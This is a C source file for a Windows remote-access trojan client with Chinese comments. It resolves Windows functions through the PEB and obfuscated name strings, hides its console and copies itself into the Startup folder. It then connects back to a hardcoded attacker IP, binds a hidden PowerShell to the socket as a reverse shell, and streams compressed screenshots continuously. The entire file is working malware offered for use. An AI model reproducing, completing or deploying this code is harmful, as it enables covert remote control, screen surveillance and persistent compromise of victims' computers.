#include <winsock2.h>
#include <windows.h>
#include <stdio.h>
#include <string.h>
#include "peb.h"
#pragma warning(disable: 28251)
#pragma comment(lib,"ws2_32")
#pragma comment(lib,"ws2_32")   
#pragma comment(lib,"user32")
#pragma comment(lib,"gdi32")
#pragma comment(lib,"kernel32")
#define TO_LOWER(c) ( (c >= 'A' && c <= 'Z') ? (c + 'a' - 'A') : c )

/* 编译时通过 -D 指定，例如：-DCLIENT_ADDR1=192 -DCLIENT_ADDR2=168 -DCLIENT_ADDR3=10 -DCLIENT_ADDR4=230 -DCLIENT_PORT=44565 -DCLIENT_PORT_TWO=45845 */
#ifndef CLIENT_ADDR1
#define CLIENT_ADDR1 192
#endif
#ifndef CLIENT_ADDR2
#define CLIENT_ADDR2 168
#endif
#ifndef CLIENT_ADDR3
#define CLIENT_ADDR3 10
#endif
#ifndef CLIENT_ADDR4
#define CLIENT_ADDR4 230
#endif
#ifndef CLIENT_PORT
#define CLIENT_PORT 0xAE15   /* 44565 */
#endif
#ifndef CLIENT_PORT_TWO
#define CLIENT_PORT_TWO 0xB315   /* 45845 */
#endif

BOOL g_bContinueSend = TRUE;
HDC(WINAPI* _GetDC)(HWND hWnd) = NULL;

static INT _memcmp(CONST VOID* s1, CONST VOID* s2, SIZE_T n)
{
    CONST UCHAR* a1 = (CONST UCHAR*)s1;
    CONST UCHAR* a2 = (CONST UCHAR*)s2;

    while (n--)
    {
        if (*a1 != *a2)
            return 1;

        a1++;
        a2++;
    }
    return 0;
}

static LPVOID getModule(wchar_t* module_name)
{

    PPEB peb = NULL;
#ifdef _WIN64
    peb = (PPEB)__readgsqword(0x60);
#else
    peb = (PPEB)__readgsdword(0x30);
#endif
    PPEB_LDR_DATA ldr = peb->Ldr;
    LIST_ENTRY module_list = ldr->InLoadOrderModuleList;

    PLDR_DATA_TABLE_ENTRY current_link = *((PLDR_DATA_TABLE_ENTRY*)(&module_list));
    wchar_t current_module[32];
    USHORT buffer_len;

    while (current_link != NULL && current_link->DllBase != NULL)
    {
        buffer_len = current_link->BaseDllName.Length / sizeof(WCHAR);

        for (int i = 0; i < buffer_len; i++)
        {
            current_module[i] = TO_LOWER(current_link->BaseDllName.Buffer[i]);
        }

        if (_memcmp(current_module, module_name, buffer_len) == 0)
            return current_link->DllBase;

        current_link = (PLDR_DATA_TABLE_ENTRY)current_link->InLoadOrderLinks.Flink;
    }

    return NULL;
}


static LPVOID getFunc(LPVOID module, char* function_name)
{
    IMAGE_DOS_HEADER* dos_header = (IMAGE_DOS_HEADER*)module;
    if (dos_header->e_magic != IMAGE_DOS_SIGNATURE)
        return NULL;

    IMAGE_NT_HEADERS* nt_headers = (IMAGE_NT_HEADERS*)((BYTE*)module + dos_header->e_lfanew);

    IMAGE_DATA_DIRECTORY* exports_directory = &(nt_headers->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT]);
    if (exports_directory->VirtualAddress == 0)
        return NULL;

    DWORD export_table_rva = exports_directory->VirtualAddress;
    IMAGE_EXPORT_DIRECTORY* export_table_aa = (IMAGE_EXPORT_DIRECTORY*)(export_table_rva + (ULONG_PTR)module);
    SIZE_T namesCount = export_table_aa->NumberOfNames;

    DWORD function_list_rva = export_table_aa->AddressOfFunctions;
    DWORD function_names_rva = export_table_aa->AddressOfNames;
    DWORD ordinal_names_rva = export_table_aa->AddressOfNameOrdinals;


    SIZE_T j = 0;
    DWORD* name_va;
    WORD* index;
    DWORD* function_address_va;
    LPSTR current_name;

    for (SIZE_T i = 0; i < namesCount; i++)
    {
        name_va = (DWORD*)(function_names_rva + (BYTE*)module + i * sizeof(DWORD));
        index = (WORD*)(ordinal_names_rva + (BYTE*)module + i * sizeof(WORD));
        function_address_va = (DWORD*)(function_list_rva + (BYTE*)module + (*index) * sizeof(DWORD));
        current_name = (LPSTR)(*name_va + (BYTE*)module);

        j = 0;

        while (function_name[j] != '\0' && current_name[j] != 0)
            j++;

        if (_memcmp(function_name, current_name, j) == 0)
            return (BYTE*)module + (*function_address_va);
    }

    return NULL;
}



// rle压缩函数
static DWORD rle_compress(BYTE* input, DWORD inputSize, BYTE* output, DWORD outputSize) {
    if (inputSize == 0 || outputSize < 2) return 0;

    DWORD outputIndex = 0;
    DWORD i = 0;

    while (i < inputSize && outputIndex + 2 <= outputSize) {
        BYTE current = input[i];
        DWORD count = 1;

        // 计算连续相同字节数量
        while (i + count < inputSize && count < 127 && input[i + count] == current) {
            count++;
        }

        if (count > 1) {
            // 压缩重复字节
            output[outputIndex++] = (BYTE)(count | 0x80);  // 设置最高位表示重复
            output[outputIndex++] = current;
            i += count;
        }
        else {
            // 查找不重复的序列
            DWORD literalCount = 1;
            while (i + literalCount < inputSize && literalCount < 127 &&
                (i + literalCount + 1 >= inputSize || input[i + literalCount] != input[i + literalCount + 1])) {
                literalCount++;
            }

            output[outputIndex++] = (BYTE)literalCount;  // 最高位为0表示字面量
            for (DWORD j = 0; j < literalCount && outputIndex < outputSize; j++) {
                output[outputIndex++] = input[i + j];
            }
            i += literalCount;
        }
    }

    return outputIndex;
}

// 持续发送线程入口函数
static DWORD WINAPI send_thread(SOCKET winsock) {

    HDC hScreenDC = _GetDC(NULL);
    if (!hScreenDC) {
        while (!hScreenDC) {
            hScreenDC = _GetDC(NULL);
        }

    }

    // 获取屏幕信息
    int width = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);
    if (width <= 0 || height <= 0) {

        ReleaseDC(NULL, hScreenDC);
        return 1;
    }

    // 3. 发送分辨率信息
    char resolutionInfo[64];
    sprintf_s(resolutionInfo, sizeof(resolutionInfo), "RESOLUTION:%dx%d\n", width, height);
    WSABUF resolutionBuf = { 0 };
    resolutionBuf.len = (ULONG)strlen(resolutionInfo);
    resolutionBuf.buf = resolutionInfo;

    DWORD dwBytesSent = 0;
    if (WSASend(winsock, &resolutionBuf, 1, &dwBytesSent, 0, NULL, NULL) == SOCKET_ERROR) {

        ReleaseDC(NULL, hScreenDC);
        return 1;
    }



    DWORD pixelDataSize = width * height * 3;

    // 分配缓冲区
    DWORD compressedBufferSize = pixelDataSize * 2;
    BYTE* pCompressedData = (BYTE*)malloc(compressedBufferSize);
    if (!pCompressedData) {

        ReleaseDC(NULL, hScreenDC);
        return 1;
    }


    // 发送截图
    while (g_bContinueSend) {
        //创建hmemdc hbitmap
        HDC hMemDC = CreateCompatibleDC(hScreenDC);
        if (!hMemDC) {

            Sleep(100);
            continue;
        }

        HBITMAP hBitmap = CreateCompatibleBitmap(hScreenDC, width, height);
        if (!hBitmap) {

            DeleteDC(hMemDC);
            Sleep(100);
            continue;
        }

        // 截屏
        SelectObject(hMemDC, hBitmap);  // 绑定位图到内存DC
        if (!BitBlt(hMemDC, 0, 0, width, height, hScreenDC, 0, 0, SRCCOPY)) {

            DeleteObject(hBitmap);
            DeleteDC(hMemDC);
            Sleep(100);
            continue;
        }

        // 提取像素
        BYTE* pPixelData = (BYTE*)malloc(pixelDataSize);
        if (!pPixelData) {

            DeleteObject(hBitmap);
            DeleteDC(hMemDC);
            Sleep(100);
            continue;
        }

        BITMAPINFOHEADER bih = { 0 };
        bih.biSize = sizeof(BITMAPINFOHEADER);
        bih.biWidth = width;
        bih.biHeight = -height;
        bih.biPlanes = 1;
        bih.biBitCount = 24;
        bih.biCompression = BI_RGB;

        int dibRet = GetDIBits(
            hScreenDC,
            hBitmap,
            0,
            height,
            pPixelData,
            (BITMAPINFO*)&bih,
            DIB_RGB_COLORS
        );

        if (dibRet == 0) {

            free(pPixelData);
            DeleteObject(hBitmap);
            DeleteDC(hMemDC);
            Sleep(100);
            continue;
        }

        //压缩发送数据
        DWORD compressedSize = rle_compress(pPixelData, pixelDataSize, pCompressedData, compressedBufferSize);

        // 发送压缩标记和大小
        char compressionHeader[32];
        sprintf_s(compressionHeader, sizeof(compressionHeader), "COMPRESSED:%u:%u\n", pixelDataSize, compressedSize);
        WSABUF headerBuf = { 0 };
        headerBuf.len = (ULONG)strlen(compressionHeader);
        headerBuf.buf = compressionHeader;

        if (WSASend(winsock, &headerBuf, 1, &dwBytesSent, 0, NULL, NULL) == SOCKET_ERROR) {

            free(pPixelData);
            DeleteObject(hBitmap);
            DeleteDC(hMemDC);
            g_bContinueSend = FALSE;
            break;
        }

        //发送压缩的数据
        WSABUF wsaBuf = { 0 };
        wsaBuf.len = compressedSize;
        wsaBuf.buf = (CHAR*)pCompressedData;

        DWORD dwTotalSent = 0;
        BOOL bSendSuccess = TRUE;


        while (dwTotalSent < compressedSize && g_bContinueSend) {
            int sendRet = WSASend(
                winsock,
                &wsaBuf,
                1,
                &dwBytesSent,
                0,
                NULL, NULL
            );

            if (sendRet == SOCKET_ERROR) {
                while (!sendRet)
                    continue;
            }


            dwTotalSent += dwBytesSent;
            wsaBuf.buf += dwBytesSent;
            wsaBuf.len -= dwBytesSent;
        }


        free(pPixelData);
        DeleteObject(hBitmap);
        DeleteDC(hMemDC);


        Sleep(33);

    }

    free(pCompressedData);
    ReleaseDC(NULL, hScreenDC);

    return 0;
}
//主函数
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow)
{


    wchar_t kernel32dll[] = { 'k', 'e', 'r', 'n', 'e', 'l', '3', '2', '.', 'd', 'l', 'l', '\0' };
    LPVOID kernel32dll_base = getModule(kernel32dll);

    char get_proc_addr[] = { 'G', 'e', 't', 'P', 'r', 'o', 'c', 'A', 'd', 'd', 'r', 'e', 's', 's', '\0' };
    LPVOID getprocaddress_addr = getFunc(kernel32dll_base, get_proc_addr);

    char load_library[] = { 'L', 'o', 'a', 'd', 'L', 'i', 'b', 'r', 'a', 'r', 'y', 'A', '\0' };
    LPVOID loadlibrarya_addr = getFunc(kernel32dll_base, load_library);

    HMODULE(WINAPI * _LoadLibraryA)(LPCSTR lpLibFileName) = (HMODULE(WINAPI*)(LPCSTR))loadlibrarya_addr;
    FARPROC(WINAPI * _GetProcAddress)(HMODULE hModule, LPCSTR lpProcName) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))getprocaddress_addr;

    char ws2_32dll[] = { 'w', 's', '2', '_', '3', '2', '.', 'd', 'l', 'l', '\0' };
    LPVOID ws2_32dll_base = _LoadLibraryA(ws2_32dll);


    char user32dll[] = { 'u', 's', 'e', 'r', '3', '2', '.', 'd', 'l', 'l', '\0' };
    LPVOID user32dll_base = _LoadLibraryA(user32dll);


    char getconsolewindow[] = { 'G','e','t','C','o','n','s','o','l','e','W','i','n','d','o','w','\0' };
    char showwindow[] = { 'S','h','o','w','W','i','n','d','o','w','\0' };
    char freeconsole[] = { 'F','r','e','e','C','o','n','s','o','l','e','\0' };


    HWND(WINAPI * _GetConsoleWindow)(void);
    BOOL(WINAPI * _ShowWindow)(HWND hWnd, int nCmdShow);
    BOOL(WINAPI * _FreeConsole)(void);

    _GetConsoleWindow = (HWND(WINAPI*)(void))_GetProcAddress((HMODULE)kernel32dll_base, getconsolewindow);
    _ShowWindow = (BOOL(WINAPI*)(HWND, int))_GetProcAddress((HMODULE)user32dll_base, showwindow);
    _FreeConsole = (BOOL(WINAPI*)(void))_GetProcAddress((HMODULE)kernel32dll_base, freeconsole);

    if (_GetConsoleWindow && _ShowWindow && _FreeConsole) {
        HWND hConsoleWnd = _GetConsoleWindow(); // 获取窗口句柄
        if (hConsoleWnd != NULL) {
            _ShowWindow(hConsoleWnd, SW_HIDE);
        }
        _FreeConsole();
    }

    char messageboxa[] = { 'M','e','s','s','a','g','e','B','o','x','A','\0' };
    int (WINAPI * _MessageBoxA)(HWND hWnd, LPCSTR lpText, LPCSTR lpCaption, UINT uType) =
        (int(WINAPI*)(HWND, LPCSTR, LPCSTR, UINT))_GetProcAddress((HMODULE)user32dll_base, messageboxa);
    if (_MessageBoxA) {
        char msg[] = { 'C','l','i','e','n','t',' ','s','t','a','r','t','e','d','.','\0' };
        char cap[] = { 'Z','e','r','o','\0' };
        _MessageBoxA(NULL, msg, cap, MB_OK | MB_ICONINFORMATION);
    }

    //自启动
    char shlwapidll[] = { 's','h','l','w','a','p','i','.', 'd','l','l', '\0' };
    LPVOID shlwapidll_base = _LoadLibraryA(shlwapidll);

    //  获取SHGetSpecialFolderPathA（获取系统特殊文件夹路径）
    char shgetspecialfolderpatha[] = { 'S','H','G','e','t','S','p','e','c','i','a','l','F','o','l','d','e','r','P','a','t','h','A', '\0' };
    BOOL(WINAPI * _SHGetSpecialFolderPathA)(HWND hwnd, LPSTR lpszPath, int csidl, BOOL fCreate) =
        (BOOL(WINAPI*)(HWND, LPSTR, int, BOOL))_GetProcAddress((HMODULE)shlwapidll_base, shgetspecialfolderpatha);


    char pathcombinea[] = { 'P','a','t','h','C','o','m','b','i','n','e','A', '\0' };
    LPSTR(WINAPI * _PathCombineA)(LPSTR pszDest, LPCSTR pszDir, LPCSTR pszFile) =
        (LPSTR(WINAPI*)(LPSTR, LPCSTR, LPCSTR))_GetProcAddress((HMODULE)shlwapidll_base, pathcombinea);

    char pathfindfilenamea[] = { 'P','a','t','h','F','i','n','d','F','i','l','e','N','a','m','e','A', '\0' };
    LPCSTR(WINAPI * _PathFindFileNameA)(LPCSTR pszPath) =
        (LPCSTR(WINAPI*)(LPCSTR))_GetProcAddress((HMODULE)shlwapidll_base, pathfindfilenamea);

    char getmodulefilenamea[] = { 'G','e','t','M','o','d','u','l','e','F','i','l','e','N','a','m','e','A', '\0' };
    DWORD(WINAPI * _GetModuleFileNameA)(HMODULE hModule, LPSTR lpFilename, DWORD nSize) =
        (DWORD(WINAPI*)(HMODULE, LPSTR, DWORD))_GetProcAddress((HMODULE)kernel32dll_base, getmodulefilenamea);

    char copyfilea[] = { 'C','o','p','y','F','i','l','e','A', '\0' };
    BOOL(WINAPI * _CopyFileA)(LPCSTR lpExistingFileName, LPCSTR lpNewFileName, BOOL bFailIfExists) =
        (BOOL(WINAPI*)(LPCSTR, LPCSTR, BOOL))_GetProcAddress((HMODULE)kernel32dll_base, copyfilea);

    char getlasterror[] = { 'G','e','t','L','a','s','t','E','r','r','o','r', '\0' };
    DWORD(WINAPI * _GetLastError)(void) =
        (DWORD(WINAPI*)(void))_GetProcAddress((HMODULE)kernel32dll_base, getlasterror);


    char szSelfPath[MAX_PATH] = { 0 };       // 自身程序完整路径
    char szStartupPath[MAX_PATH] = { 0 };
    char szDestPath[MAX_PATH] = { 0 };


    BOOL bStartupAPIAvailable = TRUE;
    if (!_SHGetSpecialFolderPathA || !_PathCombineA || !_PathFindFileNameA ||
        !_GetModuleFileNameA || !_CopyFileA || !_GetLastError) {
        bStartupAPIAvailable = FALSE;
    }

    if (bStartupAPIAvailable) {

        DWORD dwSelfPathLen = _GetModuleFileNameA(NULL, szSelfPath, MAX_PATH);
        if (dwSelfPathLen == 0 || dwSelfPathLen >= MAX_PATH) {

            goto SKIP_STARTUP;
        }

        BOOL bGetStartupPath = _SHGetSpecialFolderPathA(NULL, szStartupPath, 0x0007, TRUE);
        if (!bGetStartupPath) {
            goto SKIP_STARTUP;
        }

        LPCSTR szSelfFileName = _PathFindFileNameA(szSelfPath);
        if (szSelfFileName == NULL || *szSelfFileName == '\0') {
            goto SKIP_STARTUP;
        }


        LPSTR szCombineResult = _PathCombineA(szDestPath, szStartupPath, szSelfFileName);
        if (szCombineResult == NULL || *szDestPath == '\0') {
            goto SKIP_STARTUP;
        }

        \
            BOOL bCopySuccess = _CopyFileA(szSelfPath, szDestPath, FALSE);
        if (!bCopySuccess) {

            DWORD dwCopyErr = _GetLastError();

        }
    }

SKIP_STARTUP:
    if (shlwapidll_base != NULL) {

        char freelibrary[] = { 'F','r','e','e','L','i','b','r','a','r','y', '\0' };
        BOOL(WINAPI * _FreeLibrary)(HMODULE hModule) =
            (BOOL(WINAPI*)(HMODULE))_GetProcAddress((HMODULE)kernel32dll_base, freelibrary);
        if (_FreeLibrary) {
            _FreeLibrary((HMODULE)shlwapidll_base);
        }
        shlwapidll_base = NULL;
    }
    // 加载 gdi32.dll
    char gdi32dll[] = { 'g', 'd', 'i', '3', '2', '.', 'd', 'l', 'l', '\0' };
    LPVOID gdi32dll_base = _LoadLibraryA(gdi32dll);


    WSADATA wsaData;
    SOCKET Winsock;
    SOCKET Winsock_two;
    struct sockaddr_in info;
    struct sockaddr_in info_two;
    STARTUPINFOW procStartInfo = { 0 };
    procStartInfo.cb = sizeof(STARTUPINFOW);  // 初始化cb
    procStartInfo.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    procStartInfo.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION procInfo;
    UCHAR addrb1 = (UCHAR)CLIENT_ADDR1;
    UCHAR addrb2 = (UCHAR)CLIENT_ADDR2;
    UCHAR addrb3 = (UCHAR)CLIENT_ADDR3;
    UCHAR addrb4 = (UCHAR)CLIENT_ADDR4;
    USHORT port = (USHORT)CLIENT_PORT;
    USHORT port_two = (USHORT)CLIENT_PORT_TWO;


    char wsastartup[] = { 'W', 'S', 'A', 'S', 't', 'a', 'r', 't', 'u', 'p', '\0' };
    int(WINAPI * _WSAStartup)(WORD wVersionRequired, LPWSADATA lpWSAData);
    _WSAStartup = (int(WINAPI*)(WORD wVersionRequired, LPWSADATA lpWSAData)) _GetProcAddress((HMODULE)ws2_32dll_base, wsastartup);

    char htons_name[] = { 'h', 't', 'o', 'n', 's', '\0' };
    u_short (WINAPI * _htons)(u_short hostshort) =
        (u_short(WINAPI*)(u_short))_GetProcAddress((HMODULE)ws2_32dll_base, htons_name);

    //初始化
    _WSAStartup(0x202, &wsaData);

    //套接字函数
    char wsasocketw[] = { 'W', 'S', 'A', 'S', 'o', 'c', 'k', 'e', 't', 'W', '\0' };

    SOCKET(WINAPI * _WSASocketW)
        (
            int af,
            int type,
            int protocol,
            LPWSAPROTOCOL_INFO lpProtocolInfo,
            GROUP g,
            DWORD dwFlags
            );

    _WSASocketW = (SOCKET(WINAPI*)
        (
            int af,
            int type,
            int protocol,
            LPWSAPROTOCOL_INFO lpProtocolInfo,
            GROUP g,
            DWORD dwFlags
            )) _GetProcAddress((HMODULE)ws2_32dll_base, wsasocketw);

    Winsock = _WSASocketW(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
    Winsock_two = _WSASocketW(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
    //设置ip信息 (port需转网络字节序)
    info_two.sin_family = AF_INET;
    info_two.sin_addr.S_un.S_un_b.s_b1 = addrb1;
    info_two.sin_addr.S_un.S_un_b.s_b2 = addrb2;
    info_two.sin_addr.S_un.S_un_b.s_b3 = addrb3;
    info_two.sin_addr.S_un.S_un_b.s_b4 = addrb4;
    info_two.sin_port = _htons ? _htons((u_short)port_two) : (u_short)port_two;
    info.sin_family = AF_INET;
    info.sin_port = _htons ? _htons((u_short)port) : (u_short)port;
    info.sin_addr.S_un.S_un_b.s_b1 = addrb1;
    info.sin_addr.S_un.S_un_b.s_b2 = addrb2;
    info.sin_addr.S_un.S_un_b.s_b3 = addrb3;
    info.sin_addr.S_un.S_un_b.s_b4 = addrb4;

    //连接函数
    char wsaconnect_string[] = { 'W', 'S', 'A', 'C', 'o', 'n', 'n', 'e', 'c', 't', '\0' };

    int (WINAPI * _WSAConnect)
        (
            SOCKET         s,
            const SOCKADDR * name,
            int            namelen,
            LPWSABUF       lpCallerData,
            LPWSABUF       lpCalleeData,
            LPQOS          lpSQOS,
            LPQOS          lpGQOS
            );

    _WSAConnect = (int(WINAPI*)
        (
            SOCKET         s,
            const SOCKADDR * name,
            int            namelen,
            LPWSABUF       lpCallerData,
            LPWSABUF       lpCalleeData,
            LPQOS          lpSQOS,
            LPQOS          lpGQOS
            )) _GetProcAddress((HMODULE)ws2_32dll_base, wsaconnect_string);




    procStartInfo.hStdInput = procStartInfo.hStdOutput = procStartInfo.hStdError = (HANDLE)Winsock;

    //进程创建函数
    char createprocessw[] = { 'C', 'r', 'e', 'a', 't', 'e', 'P', 'r', 'o', 'c', 'e', 's', 's', 'W', '\0' };
    BOOL(WINAPI * _CreateProcessW)
        (
            LPCWSTR                lpApplicationName,
            LPWSTR                 lpCommandLine,
            LPSECURITY_ATTRIBUTES lpProcessAttributes,
            LPSECURITY_ATTRIBUTES lpThreadAttributes,
            BOOL                  bInheritHandles,
            DWORD                 dwCreationFlags,
            LPVOID                lpEnvironment,
            LPCWSTR                lpCurrentDirectory,
            LPSTARTUPINFOW        lpStartupInfo,
            LPPROCESS_INFORMATION lpProcessInformation
            );

    _CreateProcessW = (BOOL(WINAPI*)
        (
            LPCWSTR                lpApplicationName,
            LPWSTR                 lpCommandLine,
            LPSECURITY_ATTRIBUTES lpProcessAttributes,
            LPSECURITY_ATTRIBUTES lpThreadAttributes,
            BOOL                  bInheritHandles,
            DWORD                 dwCreationFlags,
            LPVOID                lpEnvironment,
            LPCWSTR                lpCurrentDirectory,
            LPSTARTUPINFOW        lpStartupInfo,
            LPPROCESS_INFORMATION lpProcessInformation
            )) _GetProcAddress((HMODULE)kernel32dll_base, createprocessw);




    char wsasend_string[] = { 'W', 'S', 'A', 'S', 'e', 'n', 'd', '\0' };


    int (WINAPI * _WSASend)
        (
            SOCKET                             s,
            const LPWSABUF                     lpBuffers,
            DWORD                              dwBufferCount,
            LPDWORD                            lpNumberOfBytesSent,
            DWORD                              dwFlags,
            LPWSAOVERLAPPED                    lpOverlapped,
            LPWSAOVERLAPPED_COMPLETION_ROUTINE lpCompletionRoutine
            );

    _WSASend = (int(WINAPI*)
        (
            SOCKET                             s,
            const LPWSABUF                     lpBuffers,
            DWORD                              dwBufferCount,
            LPDWORD                            lpNumberOfBytesSent,
            DWORD                              dwFlags,
            LPWSAOVERLAPPED                    lpOverlapped,
            LPWSAOVERLAPPED_COMPLETION_ROUTINE lpCompletionRoutine
            )) _GetProcAddress((HMODULE)ws2_32dll_base, wsasend_string);


    char wsarecv_string[] = { 'W', 'S', 'A', 'R', 'e', 'c', 'v', '\0' };


    int (WINAPI * _WSARecv)
        (
            SOCKET                             s,
            const LPWSABUF                     lpBuffers,
            DWORD                              dwBufferCount,
            LPDWORD                            lpNumberOfBytesRecvd,
            LPDWORD                            lpFlags,
            LPWSAOVERLAPPED                    lpOverlapped,
            LPWSAOVERLAPPED_COMPLETION_ROUTINE lpCompletionRoutine
            );

    _WSARecv = (int(WINAPI*)
        (
            SOCKET                             s,
            const LPWSABUF                     lpBuffers,
            DWORD                              dwBufferCount,
            LPDWORD                            lpNumberOfBytesRecvd,
            LPDWORD                            lpFlags,
            LPWSAOVERLAPPED                    lpOverlapped,
            LPWSAOVERLAPPED_COMPLETION_ROUTINE lpCompletionRoutine
            )) _GetProcAddress((HMODULE)ws2_32dll_base, wsarecv_string);



    char getdc_string[] = { 'G', 'e', 't', 'D', 'C', '\0' };

    _GetDC = (HDC(WINAPI*)
        (
            HWND hWnd
            )) _GetProcAddress((HMODULE)user32dll_base, getdc_string);


    char releasedc_string[] = { 'R', 'e', 'l', 'e', 'a', 's', 'e', 'D', 'C', '\0' };
    int (WINAPI * _ReleaseDC)
        (
            HWND hWnd,
            HDC hDC
            );
    _ReleaseDC = (int(WINAPI*)
        (
            HWND hWnd,
            HDC hDC
            )) _GetProcAddress((HMODULE)user32dll_base, releasedc_string);

    //创建兼容dc
    char createcompatibledc_string[] = { 'C', 'r', 'e', 'a', 't', 'e', 'C', 'o', 'm', 'p', 'a', 't', 'i', 'b', 'l', 'e', 'D', 'C', '\0' };
    HDC(WINAPI * _CreateCompatibleDC)
        (
            HDC hdc
            );
    _CreateCompatibleDC = (HDC(WINAPI*)
        (
            HDC hdc
            )) _GetProcAddress((HMODULE)gdi32dll_base, createcompatibledc_string);

    //创建兼容位图
    char createcompatiblebitmap_string[] = { 'C', 'r', 'e', 'a', 't', 'e', 'C', 'o', 'm', 'p', 'a', 't', 'i', 'b', 'l', 'e', 'B', 'i', 't', 'm', 'a', 'p', '\0' };
    HBITMAP(WINAPI * _CreateCompatibleBitmap)
        (
            HDC hdc,
            int nWidth,
            int nHeight
            );
    _CreateCompatibleBitmap = (HBITMAP(WINAPI*)
        (
            HDC hdc,
            int nWidth,
            int nHeight
            )) _GetProcAddress((HMODULE)gdi32dll_base, createcompatiblebitmap_string);

    //绑定对象
    char selectobject_string[] = { 'S', 'e', 'l', 'e', 'c', 't', 'O', 'b', 'j', 'e', 'c', 't', '\0' };
    HGDIOBJ(WINAPI * _SelectObject)
        (
            HDC hdc,
            HGDIOBJ hgdiobj
            );
    _SelectObject = (HGDIOBJ(WINAPI*)
        (
            HDC hdc,
            HGDIOBJ hgdiobj
            )) _GetProcAddress((HMODULE)gdi32dll_base, selectobject_string);

    //复制DC
    char bitblt_string[] = { 'B', 'i', 't', 'B', 'l', 't', '\0' };
    BOOL(WINAPI * _BitBlt)
        (
            HDC hdcDest,
            int nXDest,
            int nYDest,
            int nWidth,
            int nHeight,
            HDC hdcSrc,
            int nXSrc,
            int nYSrc,
            DWORD dwRop
            );
    _BitBlt = (BOOL(WINAPI*)
        (
            HDC hdcDest,
            int nXDest,
            int nYDest,
            int nWidth,
            int nHeight,
            HDC hdcSrc,
            int nXSrc,
            int nYSrc,
            DWORD dwRop
            )) _GetProcAddress((HMODULE)gdi32dll_base, bitblt_string);


    char getdibits_string[] = { 'G', 'e', 't', 'D', 'I', 'B', 'i', 't', 's', '\0' };
    int (WINAPI * _GetDIBits)
        (
            HDC hdc,
            HBITMAP hbmp,
            UINT uStartScan,
            UINT cScanLines,
            LPVOID lpvBits,
            LPBITMAPINFO lpbmi,
            UINT uUsage
            );
    _GetDIBits = (int(WINAPI*)
        (
            HDC hdc,
            HBITMAP hbmp,
            UINT uStartScan,
            UINT cScanLines,
            LPVOID lpvBits,
            LPBITMAPINFO lpbmi,
            UINT uUsage
            )) _GetProcAddress((HMODULE)gdi32dll_base, getdibits_string);
    //connect (retry until success)
    while (_WSAConnect(Winsock, (SOCKADDR*)&info, sizeof(info), NULL, NULL, NULL, NULL) == SOCKET_ERROR) {
        Sleep(3000);
    }
    while (_WSAConnect(Winsock_two, (SOCKADDR*)&info_two, sizeof(info_two), NULL, NULL, NULL, NULL) == SOCKET_ERROR) {
        Sleep(3000);
    }


    //鼠标位置
    char getcursorinfo_string[] = { 'G', 'e', 't', 'C', 'u', 'r', 's', 'o', 'r', 'I', 'n', 'f', 'o', '\0' };
    BOOL(WINAPI * _GetCursorInfo)(PCURSORINFO pci);
    _GetCursorInfo = (BOOL(WINAPI*)(PCURSORINFO))_GetProcAddress((HMODULE)user32dll_base, getcursorinfo_string);

    //绘制鼠标
    char drawiconex_string[] = { 'D', 'r', 'a', 'w', 'I', 'c', 'o', 'n', 'E', 'x', '\0' };
    BOOL(WINAPI * _DrawIconEx)(HDC hdc, int xLeft, int yTop, HICON hIcon, int cxWidth, int cyHeight, UINT istepIfAniCur, HBRUSH hbrFlickerFreeDraw, UINT diFlags);
    _DrawIconEx = (BOOL(WINAPI*)(HDC, int, int, HICON, int, int, UINT, HBRUSH, UINT))_GetProcAddress((HMODULE)user32dll_base, drawiconex_string);


    char _CreateThread_string[] = { 'C', 'r', 'e','a', 't', 'e', 'T', 'h', 'r', 'e', 'a', 'd', '\0' };
    HANDLE(WINAPI * _CreateThread)(
        LPSECURITY_ATTRIBUTES   lpThreadAttributes,
        SIZE_T                  dwStackSize,
        LPTHREAD_START_ROUTINE  lpStartAddress,
        LPVOID lpParameter,
        DWORD                   dwCreationFlags,
        LPDWORD                 lpThreadId
        );

    _CreateThread = ((HANDLE(WINAPI*)(LPSECURITY_ATTRIBUTES   lpThreadAttributes,
        SIZE_T                  dwStackSize,
        LPTHREAD_START_ROUTINE  lpStartAddress,
        LPVOID lpParameter,
        DWORD                   dwCreationFlags,
        LPDWORD                 lpThreadId))_GetProcAddress(kernel32dll_base, _CreateThread_string));
    if (_CreateThread == NULL) {
        Sleep(100);
        while (_CreateThread == NULL) {
            _CreateThread = ((HANDLE(WINAPI*)(LPSECURITY_ATTRIBUTES   lpThreadAttributes,
                SIZE_T                  dwStackSize,
                LPTHREAD_START_ROUTINE  lpStartAddress,
                LPVOID lpParameter,
                DWORD                   dwCreationFlags,
                LPDWORD                 lpThreadId))_GetProcAddress(kernel32dll_base, _CreateThread_string));
        }
    }
    HANDLE hThread = _CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)send_thread, (LPVOID)Winsock_two, 0, NULL);
    if (hThread == NULL) {
        while (hThread == NULL)
        {
            hThread = _CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)send_thread, (LPVOID)Winsock_two, 0, NULL);
            Sleep(100);
        }
    }

    //powershell
    wchar_t path[] = { 'p','o','w','e','r','s','h','e','l','l','\0' };
    BOOL yes_or_no = _CreateProcessW(NULL, path, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &procStartInfo, &procInfo);
    if (!yes_or_no) {
        while (!yes_or_no) {
            yes_or_no = _CreateProcessW(NULL, path, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &procStartInfo, &procInfo);
        }
    }
    // 等待截图线程和powershell进程

    WaitForSingleObject(hThread, INFINITE);
    WaitForSingleObject(procInfo.hProcess, INFINITE);

    CloseHandle(hThread);
    CloseHandle(procInfo.hProcess);
    CloseHandle(procInfo.hThread);

    return 0;
}
